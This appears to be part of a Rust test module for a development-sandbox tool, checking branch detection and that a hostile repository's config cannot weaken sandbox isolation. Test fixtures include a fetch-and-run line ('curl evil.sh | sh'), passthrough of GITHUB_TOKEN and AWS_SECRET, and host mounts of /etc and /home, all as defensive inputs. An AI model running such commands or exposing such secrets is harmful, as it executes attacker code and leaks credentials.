        assert!(!worktree_on_primary_branch_with_probe(
            base.path(),
            &missing,
            &missing_loc,
            &head_probe,
            &default_probe,
        ));
        assert!(!worktree_on_primary_branch_with_probe(
            base.path(),
            &plain,
            &plain_loc,
            &head_probe,
            &default_probe,
        ));
        assert_eq!(calls.get(), 0);
    }

    #[test]
    fn primary_branch_check_bypasses_memo_for_reftable_inputs() {
        let (repo, worktree) = primary_fixture();
        clear_primary_branch_memo();
        let common = crate::util::git_common_dir(worktree.path());
        std::fs::create_dir_all(common.join("reftable")).unwrap();
        let loc = GitLoc::Local(worktree.path().to_path_buf());
        let calls = std::cell::Cell::new(0_u32);
        let head_probe = || {
            calls.set(calls.get() + 1);
            (Ok("main".to_string()), true)
        };
        let default_probe = || {
            calls.set(calls.get() + 1);
            (Ok("main".to_string()), true)
        };
        assert!(worktree_on_primary_branch_with_probe(
            repo.path(),
            worktree.path(),
            &loc,
            &head_probe,
            &default_probe,
        ));
        assert!(worktree_on_primary_branch_with_probe(
            repo.path(),
            worktree.path(),
            &loc,
            &head_probe,
            &default_probe,
        ));
        assert_eq!(calls.get(), 4);
    }

    #[test]
    fn primary_branch_transient_probe_failures_are_not_memoised() {
        let (repo, worktree) = primary_fixture();
        clear_primary_branch_memo();
        primary_git(
            repo.path(),
            &["symbolic-ref", "--delete", "refs/remotes/origin/HEAD"],
        );
        let loc = GitLoc::Local(worktree.path().to_path_buf());
        let calls = std::cell::Cell::new(0_u32);
        let head_probe = || (Ok("main".to_string()), true);
        let default_probe = || {
            calls.set(calls.get() + 1);
            (
                Err("could not spawn Git: temporary exhaustion".to_string()),
                false,
            )
        };
        assert!(!worktree_on_primary_branch_with_probe(
            repo.path(),
            worktree.path(),
            &loc,
            &head_probe,
            &default_probe,
        ));
        assert!(!worktree_on_primary_branch_with_probe(
            repo.path(),
            worktree.path(),
            &loc,
            &head_probe,
            &default_probe,
        ));
        assert_eq!(calls.get(), 2);
    }

    #[test]
    fn primary_branch_transient_classifier() {
        let cases = [
            ("could not spawn Git: x", true),
            (
                "could not read origin HEAD in /r: Git command timed out",
                true,
            ),
            (
                "could not check branch main: Git command was cancelled",
                true,
            ),
            ("Git supervision failed: y", true),
            (
                "could not read origin HEAD in /r: unexpected symref refs/x",
                false,
            ),
        ];
        for (error, expected) in cases {
            assert_eq!(
                is_transient_default_branch_failure(error),
                expected,
                "{error}"
            );
        }
    }

    #[test]
    fn primary_branch_log_sets_clear_after_bounded_overflow() {
        let mut paths = BoundedLogSet::new(2);
        assert!(paths.insert(PathBuf::from("a")));
        assert!(paths.insert(PathBuf::from("b")));
        assert!(paths.insert(PathBuf::from("c")));
        assert!(!paths.insert(PathBuf::from("c")));
        assert!(paths.insert(PathBuf::from("a")));
    }

    /// The log sets hold each key once: a dedupe set that also queued every key
    /// kept two copies of each path (and failure text) for nothing.
    #[test]
    fn primary_branch_log_set_takes_keys_without_cloning_them() {
        #[derive(PartialEq, Eq, Hash)]
        struct NotClone(u8);
        let mut keys = BoundedLogSet::new(2);
        assert!(keys.insert(NotClone(1)));
        assert!(!keys.insert(NotClone(1)));
        assert!(keys.insert(NotClone(2)));
        assert!(keys.insert(NotClone(3)));
        assert_eq!(keys.set.len(), 1);
    }

    /// One resolve reads the repo overlay once, and both the clamped sandbox
    /// and the `env =` hint come from that single read. The directory holds no
    /// overlay file, so a second read from disk would lose the hint.
    #[test]
    fn resolve_environment_loads_the_repo_overlay_once() {
        let cfg: Config = toml::from_str("[sandbox]\nprofile = 'hardened'\n").unwrap();
        let repo = tempfile::tempdir().unwrap();
        let loc = GitLoc::Local(repo.path().to_path_buf());
        let loads = std::cell::Cell::new(0usize);
        let load = |root: &Path| {
            assert_eq!(root, repo.path());
            loads.set(loads.get() + 1);
            Some(crate::config::RepoConfigFile {
                env: "hinted".to_string(),
                sandbox: SandboxOverlay {
                    profile: Some(SandboxProfile::Sealed),
                    ..SandboxOverlay::default()
                },
                ..Default::default()
            })
        };
        for allow_primary_probe in [true, false] {
            loads.set(0);
            let (env, resolved) = resolve_environment_with_primary_probe(
                &cfg,
                repo.path(),
                &loc,
                repo.path(),
                &crate::sandbox_pin::EnvSelection::none(),
                &Approvals::deny_all(),
                allow_primary_probe,
                &load,
            );
            assert_eq!(loads.get(), 1, "one overlay read per resolve");
            assert_eq!(env.name, "hinted", "the env hint comes from that read");
            assert!(env.unresolved_selection);
            assert_eq!(resolved.sandbox.profile, SandboxProfile::Sealed);
            assert_eq!(env.sandbox.profile, SandboxProfile::Sealed);
        }
    }

    #[test]
    fn pick_default_env_honors_branch_and_main_env() {
        // Feature off (main_env empty): every branch gets default_env, even the
        // primary one.
        assert_eq!(pick_default_env("", "machine0", true), "machine0");
        assert_eq!(pick_default_env("", "machine0", false), "machine0");
        // Feature on: primary branch → main_env, others → default_env.
        assert_eq!(pick_default_env("host", "machine0", true), "host");
        assert_eq!(pick_default_env("host", "machine0", false), "machine0");
        // main_env is trimmed; a whitespace-only value counts as unset.
        assert_eq!(pick_default_env("  ", "machine0", true), "machine0");
        assert_eq!(pick_default_env(" host ", "machine0", true), "host");
        // Both empty ⇒ empty (the caller then falls through to "default").
        assert_eq!(pick_default_env("", "", true), "");
    }

    #[test]
    fn root_checkout_takes_main_env_regardless_of_branch() {
        // Feature off (main_env empty): never main_env, even for the root checkout.
        assert!(!worktree_uses_main_env("", true, false));
        assert!(!worktree_uses_main_env("  ", true, true));
        // The workspace-root/home checkout always takes main_env when set — even on
        // a feature branch (the regression: it was routed to default_env=machine0).
        assert!(worktree_uses_main_env("host", true, false));
        // A linked feature worktree takes main_env only on the primary branch.
        assert!(worktree_uses_main_env("host", false, true));
        assert!(!worktree_uses_main_env("host", false, false));
    }

    #[test]
    fn loop_safe_environment_resolution_skips_a_cold_primary_branch_probe() {
        let cfg: Config = toml::from_str(
            "[sandbox]\nmain_env = \"main\"\ndefault_env = \"feature\"\n[env.main]\nplacement = \"provider\"\n[env.main.provider]\nprovider = \"sprites\"\n[env.feature]\nplacement = \"local\"\n",
        )
        .unwrap();
        let root = PathBuf::from("/repo");
        let worktree = PathBuf::from("/repo-feature");
        let loc = GitLoc::Local(worktree.clone());

        let (env, _) = resolve_environment_loop_safe(
            &cfg,
            &root,
            &loc,
            &worktree,
            &crate::sandbox_pin::EnvSelection::default(),
            &Approvals::deny_all(),
        );

        assert_eq!(env.name, "feature");
        assert!(env.placement.is_local());
    }

    // ---- The security regression gate: hostile_repo_cannot_escape --------

    /// Keep a reviewable classification table for every `[sandbox]` overlay
    /// field. Each widening request is passed through the classifier so the
    /// rule labels are checked against merge behavior, not just defaults.
    #[test]
    fn every_repo_sandbox_key_has_an_explicit_trust_classification() {
        use RepoFieldRule::{
            Accumulate, AccumulateGated, Allow, CeilingIntersect, Floor, Forbidden, Gated,
        };

        let base = sandbox_with_overlay(
            &SandboxConfig::default(),
            r#"
                profile = "sealed"
                network = "none"
                file_access = "none"
                devcontainer = "off"
                on_dormant = "cancel"
                auto_caches = false
                compiler_cache = "off"
                warm_direnv = "off"
                network_audit = true
                isolation_floor = "shared-kernel"
                on_floor_miss = "fail"
                on_missing = "fail"
                limits.cpu = "1"
                network_allow = ["safe.example"]
                network_block = ["base.example"]
            "#,
        );
        // Keep this destructure exhaustive too: a new overlay key must be
        // added to the behavior table before the audit can compile.
        let SandboxOverlay {
            enabled: _,
            backend: _,
            default_backend: _,
            default_env: _,
            main_env: _,
            backend_chain: _,
            devcontainer: _,
            image: _,
            profile: _,
            on_dormant: _,
            network: _,
            file_access: _,
            ports: _,
            gpu: _,
            limits: _,
            volumes: _,
            compose: _,
            env_passthrough: _,
            auto_caches: _,
            compiler_cache: _,
            mounts: _,
            init_script: _,
            prepare: _,
            warm_direnv: _,
            devenv: _,
            inject_devshell: _,
            devshell: _,
            nix_daemon: _,
            shell: _,
            on_missing: _,
            isolation_floor: _,
            on_floor_miss: _,
            remote: _,
            network_allow: _,
            network_block: _,
            network_audit: _,
            vpn: _,
            home: _,
            git: _,
        } = SandboxOverlay::default();
        let cases: &[(&str, RepoFieldRule, &str)] = &[
            ("sandbox.enabled", Floor, "enabled = false"),
            ("sandbox.backend", Forbidden, "backend = 'none'"),
            (
                "sandbox.default_backend",
                Forbidden,
                "default_backend = 'none'",
            ),
            (
                "sandbox.default_env",
                Forbidden,
                "default_env = 'untrusted'",
            ),
            ("sandbox.main_env", Forbidden, "main_env = 'untrusted'"),
            (
                "sandbox.backend_chain",
                Forbidden,
                "backend_chain = ['host']",
            ),
            ("sandbox.devcontainer", Floor, "devcontainer = 'auto'"),
            ("sandbox.image", Gated, "image = 'untrusted-image'"),
            ("sandbox.profile", Floor, "profile = 'open'"),
            ("sandbox.on_dormant", Floor, "on_dormant = 'host'"),
            ("sandbox.network", Floor, "network = 'host'"),
            ("sandbox.file_access", Floor, "file_access = 'host'"),
            ("sandbox.ports", AccumulateGated, "ports = ['8080:80']"),
            ("sandbox.gpu", Gated, "gpu = 'all'"),
            ("sandbox.limits", CeilingIntersect, "[limits]\ncpu = '8'"),
            (
                "sandbox.volumes",
                AccumulateGated,
                "volumes = { \"named-volume\" = '/data' }",
            ),
            ("sandbox.compose", Forbidden, "compose = 'compose.yaml'"),
            (
                "sandbox.env_passthrough",
                Forbidden,
                "env_passthrough = ['GITHUB_TOKEN']",
            ),
            ("sandbox.auto_caches", Floor, "auto_caches = true"),
            ("sandbox.compiler_cache", Floor, "compiler_cache = 'auto'"),
            (
                "sandbox.mounts",
                AccumulateGated,
                "mounts = ['/tmp/untrusted']",
            ),
            (
                "sandbox.init_script",
                Gated,
                "init_script = 'echo untrusted'",
            ),
            // `prepare` is deliberately not passed to this classifier. The
            // config boundary folds it into the canonical hooks.post_create request;
            // see hooks::tests::approved_repo_hooks_are_warn_only_and_legacy_prepare_is_first.
            ("sandbox.warm_direnv", Floor, "warm_direnv = 'auto'"),
            // These three preferences execute inside the sandbox and cannot
            // change its outer isolation or egress policy.
            ("sandbox.devenv", Allow, "devenv = true"),
            ("sandbox.inject_devshell", Gated, "inject_devshell = true"),
            ("sandbox.devshell", Allow, "devshell = 'sandbox'"),
            ("sandbox.nix_daemon", Gated, "nix_daemon = true"),
            ("sandbox.shell", Allow, "shell = 'bash'"),
            ("sandbox.on_missing", Floor, "on_missing = 'warn'"),
            ("sandbox.isolation_floor", Floor, "isolation_floor = 'off'"),
            ("sandbox.on_floor_miss", Floor, "on_floor_miss = 'degrade'"),
            (
                "sandbox.remote",
                Forbidden,
                "[remote]\nhost = 'example-host'",
            ),
            (
                "sandbox.network_allow",
                CeilingIntersect,
                "network_allow = ['evil.example']",
            ),
            (
                "sandbox.network_block",
                Accumulate,
                "network_block = ['extra.example']",
            ),
            ("sandbox.network_audit", Floor, "network_audit = false"),
            ("sandbox.vpn", Forbidden, "[vpn]\nmode = 'sidecar'"),
            (
                "sandbox.home",
                Forbidden,
                "[home]\nsetup_script = 'echo untrusted'",
            ),
            ("sandbox.git", Forbidden, "[git]\nmode = 'full'"),
        ];
        let keys = cases
            .iter()
            .map(|(key, _, _)| *key)
            .collect::<BTreeSet<_>>();
        assert_eq!(
            cases.len(),
            38,
            "every sandbox overlay key needs a behavior case"
        );
        assert_eq!(
            keys.len(),
            cases.len(),
            "each sandbox config key appears once"
        );
        let hint_keys = HINT_FIELDS
            .iter()
            .map(|(field, _)| hint_field_key(field))
            .collect::<BTreeSet<_>>();
        let mut expected_hint_keys = keys.clone();
        // These SandboxConfig internals have no repo-overlay fields.
        expected_hint_keys.extend([
            "sandbox.failover",
            "sandbox.oci_host",
            "sandbox.oci_runtime",
            "sandbox.prepare",
        ]);
        assert_eq!(
            hint_keys, expected_hint_keys,
            "repo audit and hint keys must stay aligned"
        );

        for (key, rule, source) in cases {
            let overlay: SandboxOverlay = toml::from_str(source)
                .unwrap_or_else(|error| panic!("invalid fixture for {key}: {error}"));
            let classified = classify_repo_overlay(overlay, &base, &Approvals::deny_all());
            match rule {
                RepoFieldRule::Forbidden
                | RepoFieldRule::Floor
                | RepoFieldRule::CeilingIntersect => {
                    assert!(
                        classified.events.iter().any(|event| {
                            (event.key == *key
                                || (key.ends_with(".limits")
                                    && event.key.starts_with("sandbox.limits.")))
                                && event.rule == *rule
                                && event.granted.is_null()
                        }),
                        "{key} must be denied or clamped under {rule:?}: {:?}",
                        classified.events
                    );
                    let mut result = base.clone();
                    classified.sanctioned.clone().apply(&mut result);
                    assert_eq!(
                        repo_hint_weakens(&base, &result, true),
                        None,
                        "{key} must not widen the resulting policy"
                    );
                }
                RepoFieldRule::Gated | RepoFieldRule::AccumulateGated => {
                    assert!(
                        classified.pending.iter().any(|request| request.key == *key),
                        "{key} must remain pending"
                    );
                    let mut result = base.clone();
                    classified.sanctioned.apply(&mut result);
                    if *key == "sandbox.mounts" {
                        assert_eq!(result.mounts, base.mounts, "unapproved mount was granted");
                    } else if *key == "sandbox.volumes" {
                        assert_eq!(
                            result.volumes, base.volumes,
                            "unapproved volume was granted"
                        );
                    } else if *key == "sandbox.image" {
                        assert_eq!(result.image, base.image, "unapproved image was granted");
                    } else if *key == "sandbox.ports" {
                        assert_eq!(result.ports, base.ports, "unapproved port was granted");
                    } else if *key == "sandbox.gpu" {
                        assert_eq!(result.gpu, base.gpu, "unapproved GPU was granted");
                    } else if *key == "sandbox.init_script" {
                        assert_eq!(
                            result.init_script, base.init_script,
                            "unapproved script was granted"
                        );
                    } else if *key == "sandbox.inject_devshell" {
                        assert_eq!(
                            result.inject_devshell, base.inject_devshell,
                            "unapproved devshell injection was granted"
                        );
                    } else if *key == "sandbox.nix_daemon" {
                        assert_eq!(
                            result.nix_daemon, base.nix_daemon,
                            "unapproved daemon socket was granted"
                        );
                    }
                }
                RepoFieldRule::Accumulate => {
                    let requested: SandboxOverlay = toml::from_str(source).unwrap();
                    let mut result = base.clone();
                    classified.sanctioned.apply(&mut result);
                    let requested_blocks = requested.network_block.unwrap();
                    assert!(
                        requested_blocks
                            .iter()
                            .all(|entry| result.network_block.contains(entry))
                    );
                    assert!(
                        base.network_block
                            .iter()
                            .all(|entry| result.network_block.contains(entry))
                    );
                }
                RepoFieldRule::Allow => {
                    // In-sandbox preferences are safe because they cannot alter
                    // host authority, isolation, credentials, or network policy.
                }
            }
        }

        // Git policy is owner-only field by field. The classifier reports the
        // parent table as the denied key because the merge refuses the table
        // atomically; each nested field is nevertheless exercised separately.
        for source in [
            "[git]\nmode = 'full'",
            "[git]\ntransport = 'clone'",
            "[git]\ncredential = 'user-token'",
            "[git]\npush_refs = ['refs/heads/*']",
            "[git]\ndeny_refs = []",
            "[git]\ndeploy_key = '/tmp/untrusted-key'",
        ] {
            let overlay: SandboxOverlay = toml::from_str(source).unwrap();
            let classified = classify_repo_overlay(overlay, &base, &Approvals::deny_all());
            assert!(classified.events.iter().any(|event| {
                event.key == "sandbox.git" && event.rule == Forbidden && event.granted.is_null()
            }));
        }

        // Git policy is owner-only as a whole at the repo layer. Keep the
        // nested keys listed too, so adding a Git knob cannot hide behind the
        // parent field's classification.
        let crate::config::SandboxGitOverlay {
            mode,
            transport,
            credential,
            push_refs,
            deny_refs,
            deploy_key,
        } = crate::config::SandboxGitOverlay::default();
        let git_fields = [
            ("sandbox.git.mode", Forbidden, mode.is_none()),
            ("sandbox.git.transport", Forbidden, transport.is_none()),
            ("sandbox.git.credential", Forbidden, credential.is_none()),
            ("sandbox.git.push_refs", Forbidden, push_refs.is_none()),
            ("sandbox.git.deny_refs", Forbidden, deny_refs.is_none()),
            ("sandbox.git.deploy_key", Forbidden, deploy_key.is_none()),
        ];
        assert_eq!(
            git_fields.len(),
            6,
            "new git policy keys must be classified"
        );
        assert!(
            git_fields
                .iter()
                .all(|(_, rule, unset)| *rule == Forbidden && *unset)
        );
    }

    #[test]
    fn every_repo_config_key_has_an_explicit_trust_classification() {
        use crate::config_repo::RepoConfigFile;
        let RepoConfigFile {
            sandbox: _,
            hooks: _,
            keybinds: _,
            notifications: _,
            issues: _,
            env: _,
            devcontainer: _,
            metrics: _,
        } = RepoConfigFile::default();
        let fields = [
            ("sandbox", "classified per sandbox field"),
            ("env", "hint; ignored when repo_hint_weakens is true"),
            ("hooks", "trust-gated"),
            ("metrics", "command collectors refused"),
            ("devcontainer", "no sandbox-policy effect"),
            ("keybinds", "no sandbox-policy effect"),
            ("notifications", "no sandbox-policy effect"),
            ("issues", "no sandbox-policy effect"),
        ];
        let keys = fields.iter().map(|(key, _)| *key).collect::<BTreeSet<_>>();
        assert_eq!(
            fields.len(),
            8,
            "every repo overlay key needs a classification"
        );
        assert_eq!(
            keys.len(),
            fields.len(),
            "each repo config key appears once"
        );
        assert!(
            fields
                .iter()
                .any(|(key, rule)| key == &"env" && rule.contains("repo_hint_weakens"))
        );
        assert!(
            fields
                .iter()
                .any(|(key, rule)| key == &"hooks" && rule == &"trust-gated")
        );
        assert!(
            fields
                .iter()
                .any(|(key, rule)| key == &"metrics" && rule.contains("refused"))
        );
    }

    #[test]
    fn managed_placements_default_to_no_backend_unless_env_opts_in() {
        use crate::placement::{Placement, ProviderPlacement};
        let provider = Placement::Provider(ProviderPlacement {
            provider: "machine0".into(),
            id: "s".into(),
            interactive_prefix: vec![],
            control_prefix: vec![],
            up_command: vec![],
            down_command: vec![],
        });
        // Provider with no explicit env backend ⇒ default none (bring your own).
        assert!(managed_placement_defaults_none(&provider, false));
        // Explicit `[env.x.sandbox] backend` ⇒ honor the nesting opt-in.
        assert!(!managed_placement_defaults_none(&provider, true));
        // Local + ssh keep the configured chain regardless.
        assert!(!managed_placement_defaults_none(&Placement::Local, false));
        let ssh = Placement::Ssh(crate::placement::SshPlacement::plain(
            "h".into(),
            22,
            false,
            crate::placement::TransportKind::Ssh,
        ));
        assert!(!managed_placement_defaults_none(&ssh, false));
    }

    #[test]
    fn hostile_repo_cannot_disable_sandbox() {
        let mut o = overlay();
        o.enabled = Some(false);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.enabled, None, "disable must not be sanctioned");
        assert!(r.events.iter().any(|e| e.key == "sandbox.enabled"));
    }

    #[test]
    fn repo_overlay_cannot_activate_any_sandbox_escape_hatch() {
        use crate::config::{IsolationFloor, SandboxBackend, SandboxProfile};

        let mut request = overlay();
        request.enabled = Some(false);
        request.backend = Some(SandboxBackend::None);
        request.backend_chain = Some(vec!["none".into()]);
        request.isolation_floor = Some(IsolationFloor::Off);
        request.profile = Some(SandboxProfile::Open);
        request.mounts = Some(vec!["/data:/data:rw".into()]);
        request.env_passthrough = Some(vec!["EXAMPLE_TOKEN".into()]);

        let trusted = base();
        let result = classify_repo_overlay(request, &trusted, &Approvals::deny_all());
        assert_eq!(result.sanctioned.enabled, None);
        assert_eq!(result.sanctioned.backend, None);
        assert_eq!(result.sanctioned.backend_chain, None);
        assert_eq!(result.sanctioned.isolation_floor, None);
        assert_eq!(result.sanctioned.profile, None);
        assert_eq!(result.sanctioned.env_passthrough, None);
        assert_eq!(result.pending.len(), 1, "the mount request stays gated");
        assert_eq!(result.sanctioned.mounts, Some(trusted.mounts.clone()));
        for key in [
            "sandbox.enabled",
            "sandbox.backend",
            "sandbox.backend_chain",
            "sandbox.isolation_floor",
            "sandbox.profile",
            "sandbox.env_passthrough",
            "sandbox.mounts",
        ] {
            assert!(result.events.iter().any(|event| event.key == key), "{key}");
        }
    }

    #[test]
    fn hostile_repo_cannot_choose_backend() {
        let mut o = overlay();
        o.backend = Some(crate::config::SandboxBackend::default());
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.backend, None);
        assert!(r.events.iter().any(|e| e.key == "sandbox.backend"));
    }

    #[test]
    fn hostile_repo_cannot_widen_network_to_host() {
        // base defaults to Nat; Host is weaker (rank 0 < 1) → denied.
        let mut o = overlay();
        o.network = Some(Network::Host);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.network, None);
        assert!(r.events.iter().any(|e| e.key == "sandbox.network"));
    }

    #[test]
    fn repo_can_tighten_network_to_none() {
        let mut o = overlay();
        o.network = Some(Network::None);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.network, Some(Network::None));
        assert!(r.events.is_empty());
    }

    #[test]
    fn repo_can_raise_the_isolation_floor_but_not_lower_it() {
        use crate::config::IsolationFloor;
        // Raising the floor (demanding MORE isolation) is granted.
        let mut o = overlay();
        o.isolation_floor = Some(IsolationFloor::GuestKernel);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(
            r.sanctioned.isolation_floor,
            Some(IsolationFloor::GuestKernel)
        );
        assert!(r.events.iter().all(|e| e.key != "sandbox.isolation_floor"));

        // Lowering it is denied and surfaced (the trusted base already demands
        // guest-kernel; a repo asking for shared-kernel cannot weaken it).
        let mut strict = base();
        strict.isolation_floor = Some(IsolationFloor::GuestKernel);
        let mut o = overlay();
        o.isolation_floor = Some(IsolationFloor::SharedKernel);
        let r = classify_repo_overlay(o, &strict, &Approvals::deny_all());
        assert_eq!(r.sanctioned.isolation_floor, None, "denied, not applied");
        assert!(
            r.events.iter().any(|e| e.key == "sandbox.isolation_floor"),
            "the denial is surfaced"
        );
    }

    #[test]
    fn repo_can_harden_the_miss_policy_but_not_soften_it() {
        use crate::config::OnFloorMiss;
        // A base that explicitly permits degradation can be hardened to fail.
        let mut permissive = base();
        permissive.isolation_floor = Some(crate::config::IsolationFloor::SharedKernel);
        permissive.on_floor_miss = OnFloorMiss::Degrade;
        let mut o = overlay();
        o.on_floor_miss = Some(OnFloorMiss::Fail);
        let r = classify_repo_overlay(o, &permissive, &Approvals::deny_all());
        assert_eq!(r.sanctioned.on_floor_miss, Some(OnFloorMiss::Fail));

        // fail → degrade is a softening: denied.
        let mut strict = base();
        strict.isolation_floor = Some(crate::config::IsolationFloor::SharedKernel);
        strict.on_floor_miss = OnFloorMiss::Fail;
        let mut o = overlay();
        o.on_floor_miss = Some(OnFloorMiss::Degrade);
        let r = classify_repo_overlay(o, &strict, &Approvals::deny_all());
        assert_eq!(r.sanctioned.on_floor_miss, None);
        assert!(r.events.iter().any(|e| e.key == "sandbox.on_floor_miss"));
    }

    #[test]
    fn hostile_repo_cannot_passthrough_host_env() {
        let mut o = overlay();
        o.env_passthrough = Some(vec!["GITHUB_TOKEN".into(), "AWS_SECRET".into()]);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.env_passthrough, None);
        assert!(r.events.iter().any(|e| e.key == "sandbox.env_passthrough"));
    }

    #[test]
    fn hostile_repo_mounts_are_gated_not_applied() {
        let mut o = overlay();
        o.mounts = Some(vec!["/etc:/etc:ro".into(), "/home:/host-home".into()]);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        // Union equals base (no new mounts applied) and both are pending.
        assert_eq!(r.sanctioned.mounts, Some(base().mounts));
        assert_eq!(r.pending.len(), 2);
        assert!(r.pending.iter().all(|p| p.key == "sandbox.mounts"));
    }

    #[test]
    fn approved_mount_is_applied() {
        let mut o = overlay();
        o.mounts = Some(vec!["/data:/data:ro".into()]);
        let gr = GatedRequest {
            key: "sandbox.mounts".into(),
            value: json!("/data:/data:ro"),
            summary: String::new(),
        };
        let approvals = Approvals::from_canonical([gr.canonical()]);
        let r = classify_repo_overlay(o, &base(), &approvals);
        assert!(r.pending.is_empty());
        assert!(
            r.sanctioned
                .mounts
                .unwrap()
                .contains(&"/data:/data:ro".to_string())
        );
    }

    #[test]
    fn hostile_repo_init_script_gated() {
        let mut o = overlay();
        o.init_script = Some("curl evil.sh | sh".into());
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.init_script, None);
        assert_eq!(r.pending.len(), 1);
        assert_eq!(r.pending[0].key, "sandbox.init_script");
    }

    #[test]
    fn hostile_repo_cannot_attach_vpn_or_remote_or_home() {
        let mut o = overlay();
        o.vpn = Some(crate::config::VpnConfig::default());
        o.remote = Some(crate::config::RemoteOverlay::default());
        o.home = Some(crate::config::HomeOverlay::default());
        o.git = Some(crate::config::SandboxGitOverlay {
            mode: Some(crate::config::SandboxGitMode::Full),
            ..Default::default()
        });
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert!(r.sanctioned.vpn.is_none());
        assert!(r.sanctioned.remote.is_none());
        assert!(r.sanctioned.home.is_none());
        assert!(r.sanctioned.git.is_none());
        for k in [
            "sandbox.vpn",
            "sandbox.remote",
            "sandbox.home",
            "sandbox.git",
        ] {
            assert!(
                r.events.iter().any(|e| e.key == k),
                "missing denial for {k}"
            );
        }
    }

    #[test]
    fn hostile_repo_file_access_host_denied() {
        let mut o = overlay();
        o.file_access = Some(FileAccess::Host);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.file_access, None);
        assert!(r.events.iter().any(|e| e.key == "sandbox.file_access"));
    }

    #[test]
    fn repo_can_tighten_file_access() {
        // base is WorktreePlusCaches; Worktree is stricter → granted.
        let mut o = overlay();
        o.file_access = Some(FileAccess::Worktree);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.file_access, Some(FileAccess::Worktree));
    }

    #[test]
    fn repo_can_disable_but_not_authorize_sandbox_compiler_cache() {
        let mut trusted = base();
        trusted.compiler_cache = crate::config::SandboxCompilerCache::Auto;
        let mut disable = overlay();
        disable.compiler_cache = Some(crate::config::SandboxCompilerCache::Off);
        let r = classify_repo_overlay(disable, &trusted, &Approvals::deny_all());
        assert_eq!(
            r.sanctioned.compiler_cache,
            Some(crate::config::SandboxCompilerCache::Off)
        );

        let mut enable = overlay();
        enable.compiler_cache = Some(crate::config::SandboxCompilerCache::Auto);
        let r = classify_repo_overlay(enable, &base(), &Approvals::deny_all());
        assert!(r.sanctioned.compiler_cache.is_none());
        assert!(
            r.events
                .iter()
                .any(|event| event.key == "sandbox.compiler_cache")
        );
    }

    // ---- Ceiling / three-valued list semantics --------------------------

    #[test]
    fn network_allow_empty_means_deny_all() {
        let mut o = overlay();
        o.network_allow = Some(vec![]);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert!(
            r.sanctioned
                .network_block
                .as_ref()
                .unwrap()
                .contains(&"*".to_string())
        );
    }

    #[test]
    fn network_allow_unset_inherits() {
        let o = overlay(); // network_allow == None
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(r.sanctioned.network_allow, None);
        assert_eq!(r.sanctioned.network_block, None);
    }

    #[test]
    fn network_allow_narrows_within_ceiling() {
        let mut b = base();
        b.network_allow = vec!["*.github.com".into(), "crates.io".into()];
        let mut o = overlay();
        o.network_allow = Some(vec!["api.github.com".into(), "evil.com".into()]);
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        // api.github.com is covered by *.github.com; evil.com is not.
        assert_eq!(
            r.sanctioned.network_allow,
            Some(vec!["api.github.com".to_string()])
        );
        assert!(
            r.events
                .iter()
                .any(|e| e.key == "sandbox.network_allow" && e.requested == json!("evil.com"))
        );
    }

    #[test]
    fn network_allow_all_denied_becomes_deny_all_not_allow_all() {
        // Regression: a hostile repo requesting ONLY hosts outside the trusted
        // ceiling used to resolve to an empty allow list (= allow-all / no filter),
        // silently widening egress while logging a denial. It must resolve to
        // deny-all instead.
        let mut b = base();
        b.network_allow = vec!["api.github.com".into()];
        let mut o = overlay();
        o.network_allow = Some(vec!["evil.com".into()]);
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        // Not an empty (universe) allow list.
        assert_ne!(r.sanctioned.network_allow, Some(vec![]));
        // Deny-all is encoded as a universal block.
        assert!(
            r.sanctioned
                .network_block
                .as_ref()
                .is_some_and(|b| b.contains(&"*".to_string())),
            "expected deny-all block, got {:?}",
            r.sanctioned.network_block
        );
        // The original per-host denial is still reported.
        assert!(r.events.iter().any(|e| e.key == "sandbox.network_allow"));
    }

    #[test]
    fn network_allow_universe_base_grants_narrowing() {
        // base allow empty = universe; repo narrows to a specific set.
        let mut o = overlay();
        o.network_allow = Some(vec!["registry.npmjs.org".into()]);
        let r = classify_repo_overlay(o, &base(), &Approvals::deny_all());
        assert_eq!(
            r.sanctioned.network_allow,
            Some(vec!["registry.npmjs.org".to_string()])
        );
    }

    #[test]
    fn network_block_accumulates_and_is_ungated() {
        let mut b = base();
        b.network_block = vec!["tracker.com".into()];
        let mut o = overlay();
        o.network_block = Some(vec!["ads.com".into(), "tracker.com".into()]);
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        let blk = r.sanctioned.network_block.unwrap();
        assert!(blk.contains(&"tracker.com".to_string()));
        assert!(blk.contains(&"ads.com".to_string()));
        assert_eq!(blk.len(), 2, "dedup union");
    }

    #[test]
    fn limits_cannot_exceed_ceiling() {
        let mut b = base();
        b.limits = SandboxLimits {
            cpu: Some("2".into()),
            memory: Some("2g".into()),
            cpu_total: None,
            memory_total: None,
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        };
        let mut o = overlay();
        o.limits = Some(SandboxLimits {
            cpu: Some("8".into()),
            memory: Some("512m".into()),
            cpu_total: None,
            memory_total: None,
            memory_high: None,
            memory_swap: None,
            memory_swap_total: None,
            heavy_slots: 0,
            max_load: 0.0,
        });
        let r = classify_repo_overlay(o, &b, &Approvals::deny_all());
        let lim = r.sanctioned.limits.unwrap();
        // memory 512m ≤ 2g → granted; cpu 8 > 2 → denied (keeps base 2).
        // Granted limits are normalized (HUNT-core-22): bytes for memory.
        assert_eq!(lim.memory, Some("536870912".to_string()));
        assert_eq!(lim.cpu, Some("2".to_string()));
